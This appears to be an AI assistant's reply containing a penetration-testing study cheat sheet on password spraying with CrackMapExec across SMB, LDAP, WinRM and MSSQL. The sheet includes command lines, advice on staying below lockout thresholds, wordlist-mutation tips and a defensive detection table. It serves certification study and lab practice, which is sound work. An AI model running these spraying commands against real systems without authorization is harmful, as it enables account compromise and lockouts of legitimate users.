
---

### 📋 Part 2: The Cheat Sheet

`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "Password Attacks"
date: "2026-09-03"
status: complete
difficulty: intermediate
---

# Password Spraying with CrackMapExec

> **🎯 Objective:** Safely and effectively test known usernames against a targeted list of common passwords across multiple protocols without triggering account lockouts.

---

## 📋 Overview

Password spraying is a low-and-slow authentication attack. Instead of brute-forcing one account, it tests a small, highly targeted list of passwords (based on password policy or OSINT) against a large list of valid usernames. 

**Key Concepts:**
- `--continue-on-success` vs. `--no-bruteforce`
- Account Lockout Thresholds & `badpwdcount`
- Protocol-Specific Authentication Quirks (LDAP, WinRM, MSSQL)
- Interpreting CME Status Codes (Green, Red, Magenta)

---

## 🔍 Phase 1: Discovery & Execution

### 1. Standard Password Spray (File-based)
```bash
# Test a list of users against a single password (continues after first match)
crackmapexec smb <TARGET_IP> -u users.txt -p 'Inlanefreight01!' --continue-on-success

# Test a list of users against a small list of passwords (WARNING: Check lockout policy first!)
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt --continue-on-success
```

### 2. Targeted 1-to-1 Credential Check
```bash
# Pairs User 1 with Pass 1, User 2 with Pass 2. SAFE for lockout environments.
crackmapexec smb <TARGET_IP> -u userfound.txt -p passfound.txt --no-bruteforce --continue-on-success
```

### 3. Local Account Spraying
```bash
# Target local machine accounts, not the Active Directory domain
crackmapexec smb <TARGET_IP> -u Administrator -p 'Password@123' --local-auth
```

> [!TIP] Building the Wordlist
> Base your `passwords.txt` on the `--pass-pol` output. If complexity is required, use mutations like `CompanyName2023!`, `CompanyName2024!`, `SeasonYear!`.

---

## 💥 Phase 2: Vulnerability Identification & Risk Management

### Interpreting CME Output Colors

| Color | Status Code Example | Meaning | Action |
|---|---|---|---|
| 🟢 **Green** | `[+]` | Valid User + Valid Password | Proceed to enumeration/execution. |
| 🔴 **Red** | `STATUS_LOGON_FAILURE` | Invalid User OR Invalid Password | Discard or try next password. |
| 🟣 **Magenta** | `STATUS_PASSWORD_MUST_CHANGE` | Valid Creds, but blocked by policy | Use `smbpasswd` to reset (with caution). |
| 🟣 **Magenta** | `STATUS_ACCOUNT_DISABLED` | Valid Creds, but account is inactive | Note for reporting; cannot be used. |
| 🟣 **Magenta** | `STATUS_INVALID_LOGON_HOURS` | Valid Creds, but wrong time of day | Note the restriction; try later or pivot. |

### Account Lockout Safety Checklist
- [ ] Verify `Account Lockout Threshold` via `--pass-pol`. If "None", spraying is safe.
- [ ] If threshold is `5`, **never** test more than 3-4 passwords per user.
- [ ] Remember: Failed attempts aggregate **across all protocols** (e.g., 2 fails on SMB + 3 fails on WinRM = Locked).
- [ ] Monitor `badpwdcount` using valid credentials to gauge how close you are to the limit.

---

## ⚔️ Phase 3: Protocol-Specific Exploitation

### Attack Vector 1: LDAP (Requires FQDN)
*LDAP will fail with an IP address. You must resolve the domain name.*
```bash
# Add to /etc/hosts if DNS is not configured:
# 10.129.203.121  inlanefreight.htb dc01.inlanefreight.htb

crackmapexec ldap dc01.inlanefreight.htb -u users.txt -p passwords.txt --continue-on-success
```

### Attack Vector 2: WinRM (Remote Execution Check)
*Valid SMB credentials might fail on WinRM if the user lacks "Remote Management Users" rights.*
```bash
crackmapexec winrm <TARGET_IP> -u userfound.txt -p passfound.txt --no-bruteforce --continue-on-success
# Look for "(Pwn3d!)" indicating the user can execute remote commands.
```

### Attack Vector 3: MSSQL (3 Authentication Modes)
```bash
# 1. Active Directory Account (Default)
crackmapexec mssql <TARGET_IP> -u grace -p 'Pass123!' -d inlanefreight.htb

# 2. Local Windows Account (Use a dot for the domain)
crackmapexec mssql <TARGET_IP> -u grace -p 'Pass123!' -d .

# 3. SQL Server Local Account (Database-specific)
crackmapexec mssql <TARGET_IP> -u grace -p 'Pass123!' --local-auth
```

---

## 🧠 Phase 4: Post-Exploitation & Cleanup

### Checking Bad Password Count
```bash
# Use a known good credential to query the bad password count of all users
crackmapexec smb <TARGET_IP> --users -u <valid_user> -p <valid_pass>
```

### Resetting a "Password Must Change" Account
```bash
# Use Impacket's smbpasswd to satisfy the requirement
smbpasswd -r <TARGET_IP> -U <username>
# Enter old password, then new password twice.
```
> [!WARNING] Operational Security
> Only change passwords on dormant, test, or service accounts. Changing an active user's password will trigger helpdesk tickets and alert the Blue Team. Always get written authorization.

---

## 🗺️ Exam Mental Model

```text
Gather Users (NULL/OSINT) -> Check Pass-Pol (Lockout?) -> Build Targeted Wordlist -> Spray SMB (--continue-on-success) -> Check WinRM/LDAP/MSSQL for privileged access -> Verify badpwdcount -> Pivot.
```

> [!SUCCESS] Password Spraying Rule of Thumb
> When in doubt, use `--no-bruteforce` with a 1-to-1 user/pass list. It is the safest way to validate leaked credentials without risking domain-wide account lockouts.

---

## 🛡️ Defensive Perspective

| Attack / Misconfiguration | Detection | Mitigation |
|---|---|---|
| Password Spraying | SIEM alerts on multiple failed logins across *many* usernames from a single source IP. | Enforce Account Lockout (e.g., 5 attempts), implement MFA, block legacy auth. |
| Dormant Accounts with Weak Passwords | Audit logs showing successful logins to accounts inactive for >90 days. | Disable or delete unused accounts; enforce strict password history/complexity. |
| Cross-Protocol Lockout Evasion | Correlating failed auth events across SMB, RDP, and WinRM for the same user. | Centralized logging (SIEM) with user-entity behavior analytics (UEBA). |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. `--continue-on-success` ensures you find *all* users with a weak password, not just the first one.
> 2. `--no-bruteforce` maps User 1 to Pass 1, preventing accidental brute-force lockouts.
> 3. LDAP spraying **requires** an FQDN, not an IP address.
> 4. MSSQL has three auth types: Domain (`-d domain`), Local Windows (`-d .`), and SQL (`--local-auth`).
> 5. Failed login attempts count cumulatively across **all** protocols in Active Directory.

---

## 🔗 Related Topics

- [[Kerbrute: Username Enumeration]]
- [[Active Directory: Account Lockout Policies]]
- [[Impacket: smbpasswd]]
- [[Post-Exploitation: WinRM & PowerShell Remoting]]

---

## 🧪 Practice

- [ ] Create a `users.txt` and `passwords.txt` based on a mock company's password policy.
- [ ] Run a safe spray using `--no-bruteforce` and verify the output.
- [ ] Attempt an LDAP spray against an IP, observe the error, fix it via `/etc/hosts`, and succeed.
- [ ] Test all three MSSQL authentication flags against a target to understand the difference in output.
```

Let me know if you are ready for the next section, or if you want to practice building a custom password mutation wordlist based on a specific password policy!